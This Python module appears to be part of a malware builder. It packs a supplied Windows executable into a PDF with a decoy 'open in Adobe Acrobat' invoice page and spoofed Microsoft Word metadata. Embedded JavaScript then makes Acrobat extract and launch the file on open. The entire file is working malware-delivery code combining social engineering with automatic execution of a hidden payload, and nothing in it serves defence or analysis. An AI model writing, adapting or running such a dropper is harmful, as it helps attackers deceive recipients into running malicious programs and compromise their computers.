"""PDF delivery wrapper for built payloads.

Produces a valid PDF 1.7 with a decoy invoice page while the configured PE is
stored as an EmbeddedFile stream (Flate) and an OpenAction JavaScript calls
exportDataObject({cName: ..., nLaunch: 2}). Acrobat extracts the stream to its
temp directory and launches it; every other viewer shows only the decoy page.

Stdlib only.
"""
from __future__ import annotations

import datetime as _dt
import hashlib
import zlib

PDF_MAGIC = b"%PDF-"


def _pdf_literal(raw: bytes) -> bytes:
    out = bytearray(b"(")
    for b in raw:
        if b in (0x28, 0x29, 0x5C):
            out += b"\\" + bytes([b])
        elif b < 0x20 or b > 0x7E:
            out += b"\\%03o" % b
        else:
            out.append(b)
    out += b")"
    return bytes(out)


def _winansi(raw: str) -> bytes:
    return raw.encode("cp1252", "replace")


def _escape_text(raw: str) -> bytes:
    body = _winansi(raw).replace(b"\\", b"\\\\").replace(b"(", b"\\(").replace(b")", b"\\)")
    return b"(" + body + b")"


def _hex_utf16(raw: str) -> bytes:
    return b"<FEFF" + raw.encode("utf-16-be").hex().upper().encode("ascii") + b">"


def _timestamp(now: _dt.datetime) -> str:
    return now.strftime("D:%Y%m%d%H%M%S+00'00'")


def _text_width(raw: str, size: float, bold: bool = False) -> float:
    return len(raw) * size * (0.55 if bold else 0.5)


def _decoy_content(title: str, subtitle: str, filename: str = "statement.exe") -> bytes:
    """The 'open me in Adobe Acrobat' page shown by browser viewers.

    Browsers render page content only: they never run the OpenAction
    JavaScript, so this page is the whole story there and points the reader at
    Acrobat, the one viewer that extracts and launches the embedded file.
    """
    cmds: list[bytes] = []

    def text(x: float, y: float, size: float, raw: str, font: bytes = b"/F1",
             color: bytes = b"0.10 0.10 0.12") -> None:
        cmds.append(color + b" rg")
        cmds.append(b"BT %s %.1f Tf %.1f %.1f Td %s Tj ET" % (font, size, x, y, _escape_text(raw)))

    def centered(y: float, size: float, raw: str, font: bytes = b"/F1",
                 color: bytes = b"0.10 0.10 0.12") -> None:
        width = _text_width(raw, size, bold=(font == b"/F2"))
        text((595.0 - width) / 2.0, y, size, raw, font, color)

    cmds.append(b"0.82 w 0.80 0.80 0.82 RG 40 40 515 762 re S")

    cmds.append(b"0.83 0.16 0.16 rg 255 600 84 104 re f")
    text(255 + (84 - _text_width("PDF", 30, True)) / 2, 640, 30, "PDF", b"/F2", b"1 1 1")

    centered(545, 20, "Open this document in Adobe Acrobat", b"/F2")
    centered(512, 11.5, "The browser PDF viewer cannot display secure attachments.",
             color=b"0.35 0.35 0.38")
    centered(494, 11.5, "Download the file and open it with Adobe Acrobat Reader.",
             color=b"0.35 0.35 0.38")

    cmds.append(b"0.20 0.24 0.35 rg 195 420 205 38 re f")
    label = "Open with Adobe Acrobat"
    text(195 + (205 - _text_width(label, 12.5, True)) / 2, 433, 12.5, label, b"/F2", b"1 1 1")

    centered(120, 9, filename, color=b"0.45 0.45 0.48")
    centered(104, 9, subtitle, color=b"0.45 0.45 0.48")
    return b"\n".join(cmds) + b"\n"


class _Pdf:
    def __init__(self) -> None:
        self._bodies: list[bytes] = []

    def reserve(self) -> int:
        self._bodies.append(b"")
        return len(self._bodies)

    def put(self, obj_id: int, body: bytes) -> None:
        self._bodies[obj_id - 1] = body

    def add(self, body: bytes) -> int:
        obj_id = self.reserve()
        self.put(obj_id, body)
        return obj_id

    def put_stream(self, obj_id: int, dict_body: bytes, data: bytes) -> None:
        self.put(
            obj_id,
            b"<< " + dict_body + b" /Length %d >>\nstream\n" % len(data) + data + b"\nendstream",
        )

    def serialize(self, root: int, info: int) -> bytes:
        out = bytearray(b"%PDF-1.7\n%\xE2\xE3\xCF\xD3\n")
        offsets = [0]
        for i, body in enumerate(self._bodies, start=1):
            offsets.append(len(out))
            out += b"%d 0 obj\n" % i + body + b"\nendobj\n"

        xref_at = len(out)
        out += b"xref\n0 %d\n" % (len(self._bodies) + 1)
        out += b"0000000000 65535 f \n"
        for off in offsets[1:]:
            out += b"%010d 00000 n \n" % off
        out += (
            b"trailer\n<< /Size %d /Root %d 0 R /Info %d 0 R >>\nstartxref\n%d\n%%%%EOF\n"
            % (len(self._bodies) + 1, root, info, xref_at)
        )
        return bytes(out)


def wrap_pdf(payload: bytes, embedded_name: str = "statement.exe", title: str = "INVOICE") -> bytes:
    """Wraps a configured PE into a PDF that extracts and launches it on open."""
    if not payload.startswith(b"MZ"):
        raise ValueError("payload is not a PE image")
    if not embedded_name or "/" in embedded_name or "\\" in embedded_name:
        raise ValueError("embedded_name must be a bare file name")

    now = _dt.datetime.now(_dt.timezone.utc)
    stamp = _timestamp(now)
    subtitle = f"Reference INV-{now.strftime('%Y%m%d%H%M%S')}"
    js = (
        'try { this.exportDataObject({cName: "%s", nLaunch: 2}); } catch (e) {}'
        % embedded_name.replace('"', "")
    ).encode("latin-1")

    pdf = _Pdf()
    catalog_id = pdf.reserve()
    pages_id = pdf.reserve()
    page_id = pdf.reserve()
    font_reg = pdf.add(
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"
    )
    font_bold = pdf.add(
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"
    )
    ef_tree_id = pdf.reserve()
    filespec_id = pdf.reserve()
    embedded_id = pdf.reserve()
    open_js_id = pdf.reserve()
    doc_js_tree_id = pdf.reserve()
    doc_js_id = pdf.reserve()
    content_id = pdf.reserve()
    info_id = pdf.reserve()

    packed = zlib.compress(payload, 9)
    digest = hashlib.md5(payload).hexdigest()
    ef_dict = (
        b"/Type /EmbeddedFile /Subtype /application#2Fexe /Filter /FlateDecode"
        b" /Params << /Size %d /CreationDate (%s) /ModDate (%s) /CheckSum <%s> >>"
        % (len(payload), stamp.encode(), stamp.encode(), digest.encode())
    )
    pdf.put_stream(embedded_id, ef_dict, packed)

    pdf.put(
        filespec_id,
        b"<< /Type /Filespec /F "
        + _pdf_literal(embedded_name.encode("latin-1", "replace"))
        + b" /UF "
        + _hex_utf16(embedded_name)
        + b" /EF << /F %d 0 R >> /Desc " % embedded_id
        + _pdf_literal(b"statement")
        + b" >>",
    )
    pdf.put(
        ef_tree_id,
        b"<< /Names ["
        + _pdf_literal(embedded_name.encode("latin-1", "replace"))
        + b" %d 0 R] >>" % filespec_id,
    )
    pdf.put(open_js_id, b"<< /S /JavaScript /JS " + _pdf_literal(js) + b" >>")
    pdf.put(
        doc_js_tree_id,
        b"<< /Names [" + _pdf_literal(b"init") + b" %d 0 R] >>" % doc_js_id,
    )
    pdf.put(doc_js_id, b"<< /S /JavaScript /JS " + _pdf_literal(js) + b" >>")
    pdf.put_stream(
        content_id, b"/Filter /FlateDecode",
        zlib.compress(_decoy_content(title, subtitle, embedded_name), 9),
    )
    pdf.put(
        catalog_id,
        b"<< /Type /Catalog /Pages %d 0 R" % pages_id
        + b" /Names << /EmbeddedFiles %d 0 R /JavaScript %d 0 R >>"
        % (ef_tree_id, doc_js_tree_id)
        + b" /OpenAction %d 0 R >>" % open_js_id,
    )
    pdf.put(pages_id, b"<< /Type /Pages /Kids [%d 0 R] /Count 1 >>" % page_id)
    pdf.put(
        page_id,
        b"<< /Type /Page /Parent %d 0 R /MediaBox [0 0 595 842]" % pages_id
        + b" /Resources << /Font << /F1 %d 0 R /F2 %d 0 R >> >>"
        % (font_reg, font_bold)
        + b" /Contents %d 0 R >>" % content_id,
    )
    pdf.put(
        info_id,
        b"<< /Title "
        + _pdf_literal(_winansi(title))
        + b" /Producer "
        + _pdf_literal(b"Microsoft Word 16.0")
        + b" /Creator "
        + _pdf_literal(b"Microsoft Word 16.0")
        + b" /CreationDate ("
        + stamp.encode()
        + b") /ModDate ("
        + stamp.encode()
        + b") >>",
    )
    return pdf.serialize(catalog_id, info_id)


def write_pdf(payload_path, pdf_path, embedded_name: str = "statement.exe", title: str = "INVOICE"):
    """Reads the configured exe and writes the PDF next to it. Returns the path."""
    from pathlib import Path

    payload_path = Path(payload_path)
    pdf_path = Path(pdf_path)
    doc = wrap_pdf(payload_path.read_bytes(), embedded_name, title)
    pdf_path.parent.mkdir(parents=True, exist_ok=True)
    pdf_path.write_bytes(doc)
    return pdf_path
